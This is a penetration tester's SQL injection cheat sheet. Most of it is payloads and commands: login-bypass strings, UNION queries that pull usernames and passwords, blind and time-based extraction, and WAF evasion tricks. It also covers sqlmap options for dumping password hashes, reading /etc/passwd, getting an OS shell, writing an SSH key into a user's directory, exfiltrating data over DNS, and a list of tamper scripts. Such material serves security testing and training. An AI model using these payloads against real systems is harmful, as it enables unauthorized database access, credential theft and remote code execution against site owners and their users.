# SQL Injection

- Injecting arbitrary SQL into a query being run by the application
- Due to user input that is not sanitised before being executed as part of a SQL query

## Discovery

- Determine what you are injecting into 
  - SELECT
  - INSERT INTO
  - DELETE FROM
- Inject Strings that cause an error
  - '
  - )'
- Try and get math to work
  - =100-5
- Vulnerability can be inferred (nothing or something not being returned)
  - Can be a HTTP error Code (200 vs 400 vs 302 etc)
  - Can be visible (a SQL error returned in response)
- Make sure it is the injection string causing the error. It could also be because the field is expecting a certain value/type or a WAF response
  - '  vs \\'
  - @@versionz vs @@version
  - sleep(5) vs slep(5)
- Try Boolean Statements
  - 1234 or 2 LIKE 2'
  - 1234 or 2 LIKE 1'

### Entry Point Chars

```
'
%27
''
#
%23
;
%3B
)
*
1 or 1=1
1' or 1=1
1" or 1=1
1 and 1=2
```

### WAF

- WAF may be in place 
- Lots Possible bypasses
  - Remove spaces
  - Use comments for whitespace
  - Change case
  - Use 44737883=44737883 instead of 1=1
  - Use different operators 

#### WAF Blocks Comma

- Use OFFSET, FROM or JOIN

  ```
  LIMIT 1 OFFSET 0
  SUBSTR('SQL; FROM 1 FOR 1).
  UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
  ```

  

#### WAF Blocks Equal

- Use LIKE, NOT IN, IN

```
?id=1 and substring(version(),1,1)like(5)
?id=1 and substring(version(),1,1)not in(4,3)
?id=1 and substring(version(),1,1)in(4,3)
```

## Database Identification

### Concatenation

```
'foo'||'bar' #oracle,Postgresql
'foo'+'bar' #MSSQL
'foo' 'bar' #mysql
```

### Comments

```
-- #oracle,mssql,Postgresql
/*blah*/ #mssql,mysql,postgresql
# #mysql
-- #mysql (space after the dashes)


```

### DB Version

```
SELECT banner FROM v$version #oracle
SELECT version FROM v$instance #oracle
SELECT @@version #MSSQL, MYSQL
SELECT version() #postgresql
```

### Time

```
dbms_pipe.receive_message(('a'),10 #oracle
WAITFOR DELAY '0:0:10' #mssql
SELECT pg_sleep(10) #postgresql
SELECT sleep(10) #mysql
```

## Attacks

### Bypassing Login Screens

```
user' --
user ' #
user '/*
' or 1=1--
' or 1=1#
' or 1=1/*
') or '1'='1--
') or ('1'='1--
or true--
" or true --
") or true --
or 2 like 2
```

### Union Based

- Lets you execute one or more additional select queries and append the results to the original query 

```
SELECT a,b,c FROM table UNION SELECT d,e FROM other
```

- Must have the same number of columns 
- Data types must match 
- In ORACLE every SELECT must include a FROM attribute

```
' UNION SELECT NULL FROM DUAL--
```

#### How many columns?

- Increment ORDER BY clause to find the column index when an error occurs telling you you are out of range 

```
' ORDER BY 1--
...
' ORDER BY 20
```

- Use UNION SELECT with NULL values until an error occurs telling you there are too many columns etc. 

```
' UNION SELECT NULL --
' UNION SELECT NULL,NULL --
...
' UNION SELECT NULL,NULL,NULL,NULL,NULL --

```

- Once you know how many rows enter data to determine the data type of the column
- Check for errors that indicate if the data type is incorrect 

```
' UNION SELECT 'a',NULL,NULL,NULL--
```

- Then begin to retrieve information from the database

```
'UNION SELECT @@version,1 --
'UNION SELECT null, table_name from information_schema.tables#
'UNION SELECT null, column_name from information_schema.columns where table_name='users'#
' UNION SELECT username,password FROM users--
```

- CONCAT can be used where you only have one column of string type 

```
'UNION SELECT null, CONCAT(user,0x0a,password) from users #
' UNION SELECT username || '~' || password from creds--
```

### Blind

- You won't always get the DB contents in the response
- Often have to infer errors or subtle differences in the page 
  - A message appearing vs not appearing etc
- Boolean - one response for true, one response for false
- Time - page returns when false, sleeps when true 
- First step is to to determine the true or false responses and save these in repeater tabs
- Extract one letter from a vlue using SUBSTRING

#### Substring

```
SUBSTRING(version(),1,1)='L'
```

- This will extract the first character from the database version and compare it to L. If it is L you get the true condition, otherwise the false 
- The first 1 is which letter from the string to extract
- The second 1 is how many characters we are extracting 
- I like to use cluster bomb
  - Put one fuzz point on the character number
  - One on the Character
  - Run attack
  - Order by length, then on payload option 1 
  - The whole version string should be retrieved 

#### Time Based 

```
a'if (ascii(lower(substring((user),1,1)))=FUZZPOINT)waitfor delay '00:00:10'--
```

- Set a fuzzpoint 
- Set the Fuzzlist to be ASCII codes
- Will get a 10 second delay when the ASCII code matches the first character of the user
- Then enumerate the first 1 to check for the second character and so on

## SQLMap

- Best tool for SQL injection identification and exploitation
- I like to use Request files 

```
sqlmap -r file.txt --force-ssl --level 3 --risk 3 --dbms --proxy="http://127.0.0.1:8080"
```

- Level

```
1 - Default, limited number of tests 
2 - Includes HTTP Cookies 
3 - Includes User Agent/Referer Headers
5- Most verbose
```

- Risk

```
1 - default
2 - includes heavy query time based
3 - Addes OR based 
```

- Suffix
  - Adding --suffix="--" can help with MYSQL 

```
--suffix="--"
--suffix="--%20"
--suffix="%20%20"
--suffix=" "
```

- If the app trashes sessions after unsuccessful requests use the following with values to keep the session alive 

```
--safe-url
--safe-post
--safe-req
--safe-freq
```

- Specify an arbitrary injection point with *
- Techniques

```
B - Boolean
E - Error
U - Union
S - Stacked
T - Time 
Q - Inline Query
```

- DNS Exfiltration

- - Point it at your DNS server for Blind exfiltration of data

  ```
  --dns-domain blah.blah.com
  ```

  ### Post Exploitation

- Retrieve All

  - Can take a very long time if blind/timebased 

```
--all
```

- Banner

```
-b
--banner
```

- DBMS user

```
--current-user
```

- Current DB

```
--current-db
```

- Hostname

```
--hostname
```

- Are you DBA?

```
--is-dba
```

- List DBMS Users

```
--user
```

- List DBMS user Password Hashes

```
--passwords 
```

- List your privileges

```
--privileges
```

- What DBS are there?

```
--dbs
```

- What Tables are in the DB?

```
--tables <DB Name>
--exclude-sysdbs #excludes system tables
-D #enumerates all tables
```

- Enumerate Table Columns

```
--columns
-C <column Name>
-D <DB Name>
-T <table Name>
--columns -D test -T users -C name
```

- Enumerate Schema

```
--schema
--exclude-sysdbs
```

- Dump a DB table

```
--dump
--T <table Name>
--C <column Name, CSV List>
--D <DB Name>
--Start #start from a certain entry
--stop #stop at an entry
--first #From first x character
--last  # From last x character
--dump -D test -T users -C name --start 1 --stop 10

--dump-al #dumps all DB tables the user has read access to 
```

- Search
  - Specific DB names
  - Specific table names
  - Column names

```
--search
--search -c users,passwords,number
--search -T users,admins,finance
--search -D db1,db2,db3
```

- Brute Force Entries 

```
--commontables
--common-columns
txt/common-tables.txt
txt/common-columns.txt
```

- Custom Query

```
--sql-query "SELECT X"
```

- Shells

```
--sql-shell
--os-shell
--os-pwn
--file-write=/root/.ssh/id_rsa.pub --file-destination=/home/user/.ssh/
```

- File Read
  - MYSQL
  - PostgreSQL
  - MSSQL
  - Can include binary files

```
--file-read
--file-read /etc/passwd
```

- File Write
  - MySQL
  - PostgreSQL
  - MSSQL
  - Can Include binary files

```
--file-write
--file-dest
--file-write "/tmp/shell" --file-dest "/tmp/shell"
```



### Tamper Scripts

- Can be very useful when there is a WAF/Some filtering
- Identify first what is being blocked

```
--identify=waf
```

- Then use a tamper

```
--tamper=
--tamper="between,randomcase"
```

| amper                        | Description                                                  |
| ---------------------------- | ------------------------------------------------------------ |
| 0x2char.py                   | Replaces each (MySQL) 0x encoded string with equivalent CONCAT(CHAR(),…) counterpart |
| apostrophemask.py            | Replaces apostrophe character with its UTF-8 full width counterpart |
| apostrophenullencode.py      | Replaces apostrophe character with its illegal double unicode counterpart |
| appendnullbyte.py            | Appends encoded NULL byte character at the end of payload    |
| base64encode.py              | Base64 all characters in a given payload                     |
| between.py                   | Replaces greater than operator ('>') with 'NOT BETWEEN 0 AND #' |
| bluecoat.py                  | Replaces space character after SQL statement with a valid random blank character.Afterwards replace character = with LIKE operator |
| chardoubleencode.py          | Double url-encodes all characters in a given payload (not processing already encoded) |
| charencode.py                | URL-encodes all characters in a given payload (not processing already encoded) (e.g. SELECT -> %53%45%4C%45%43%54) |
| charunicodeencode.py         | Unicode-URL-encodes all characters in a given payload (not processing already encoded) (e.g. SELECT -> %u0053%u0045%u004C%u0045%u0043%u0054) |
| charunicodeescape.py         | Unicode-escapes non-encoded characters in a given payload (not processing already encoded) (e.g. SELECT -> \u0053\u0045\u004C\u0045\u0043\u0054) |
| commalesslimit.py            | Replaces instances like 'LIMIT M, N' with 'LIMIT N OFFSET M' |
| commalessmid.py              | Replaces instances like 'MID(A, B, C)' with 'MID(A FROM B FOR C)' |
| commentbeforeparentheses.py  | Prepends (inline) comment before parentheses (e.g. ( -> /**/() |
| concat2concatws.py           | Replaces instances like 'CONCAT(A, B)' with 'CONCAT_WS(MID(CHAR(0), 0, 0), A, B)' |
| charencode.py                | Url-encodes all characters in a given payload (not processing already encoded) |
| charunicodeencode.py         | Unicode-url-encodes non-encoded characters in a given payload (not processing already encoded) |
| equaltolike.py               | Replaces all occurances of operator equal ('=') with operator 'LIKE' |
| escapequotes.py              | Slash escape quotes (' and ")                                |
| greatest.py                  | Replaces greater than operator ('>') with 'GREATEST' counterpart |
| halfversionedmorekeywords.py | Adds versioned MySQL comment before each keyword             |
| htmlencode.py                | HTML encode (using code points) all non-alphanumeric characters (e.g. ‘ -> ') |
| ifnull2casewhenisnull.py     | Replaces instances like ‘IFNULL(A, B)’ with ‘CASE WHEN ISNULL(A) THEN (B) ELSE (A) END’ counterpart |
| ifnull2ifisnull.py           | Replaces instances like 'IFNULL(A, B)' with 'IF(ISNULL(A), B, A)' |
| informationschemacomment.py  | Add an inline comment (/**/) to the end of all occurrences of (MySQL) “information_schema” identifier |
| least.py                     | Replaces greater than operator (‘>’) with ‘LEAST’ counterpart |
| lowercase.py                 | Replaces each keyword character with lower case value (e.g. SELECT -> select) |
| modsecurityversioned.py      | Embraces complete query with versioned comment               |
| modsecurityzeroversioned.py  | Embraces complete query with zero-versioned comment          |
| multiplespaces.py            | Adds multiple spaces around SQL keywords                     |
| nonrecursivereplacement.py   | Replaces predefined SQL keywords with representations suitable for replacement (e.g. .replace("SELECT", "")) filters |
| overlongutf8.py              | Converts all characters in a given payload (not processing already encoded) |
| overlongutf8more.py          | Converts all characters in a given payload to overlong UTF8 (not processing already encoded) (e.g. SELECT -> %C1%93%C1%85%C1%8C%C1%85%C1%83%C1%94) |
| percentage.py                | Adds a percentage sign ('%') infront of each character       |
| plus2concat.py               | Replaces plus operator (‘+’) with (MsSQL) function CONCAT() counterpart |
| plus2fnconcat.py             | Replaces plus operator (‘+’) with (MsSQL) ODBC function {fn CONCAT()} counterpart |
| randomcase.py                | Replaces each keyword character with random case value       |
| randomcomments.py            | Add random comments to SQL keywords                          |
| securesphere.py              | Appends special crafted string                               |
| sp_password.py               | Appends 'sp_password' to the end of the payload for automatic obfuscation from DBMS logs |
| space2comment.py             | Replaces space character (' ') with comments                 |
| space2dash.py                | Replaces space character (' ') with a dash comment ('--') followed by a random string and a new line ('\n') |
| space2hash.py                | Replaces space character (' ') with a pound character ('#') followed by a random string and a new line ('\n') |
| space2morehash.py            | Replaces space character (' ') with a pound character ('#') followed by a random string and a new line ('\n') |
| space2mssqlblank.py          | Replaces space character (' ') with a random blank character from a valid set of alternate characters |
| space2mssqlhash.py           | Replaces space character (' ') with a pound character ('#') followed by a new line ('\n') |
| space2mysqlblank.py          | Replaces space character (' ') with a random blank character from a valid set of alternate characters |
| space2mysqldash.py           | Replaces space character (' ') with a dash comment ('--') followed by a new line ('\n') |
| space2plus.py                | Replaces space character (' ') with plus ('+')               |
| space2randomblank.py         | Replaces space character (' ') with a random blank character from a valid set of alternate characters |
| symboliclogical.py           | Replaces AND and OR logical operators with their symbolic counterparts (&& and |
| unionalltounion.py           | Replaces UNION ALL SELECT with UNION SELECT                  |
| unmagicquotes.py             | Replaces quote character (') with a multi-byte combo %bf%27 together with generic comment at the end (to make it work) |
| uppercase.py                 | Replaces each keyword character with upper case value 'INSERT' |
| varnish.py                   | Append a HTTP header 'X-originating-IP'                      |
| versionedkeywords.py         | Encloses each non-function keyword with versioned MySQL comment |
| versionedmorekeywords.py     | Encloses each keyword with versioned MySQL comment           |
| xforwardedfor.py             | Append a fake HTTP header 'X-Forwarded-For'                  |

### Resources

<https://portswigger.net/web-security/sql-injection/union-attacks>

[https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection#polyglot-injection-multicontext](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL Injection#polyglot-injection-multicontext)

<https://www.netsparker.com/blog/web-security/sql-injection-cheat-sheet/#UnionInjections>

<https://gerbenjavado.com/manual-sql-injection-discovery-tips/>

<https://github.com/sqlmapproject/sqlmap/wiki>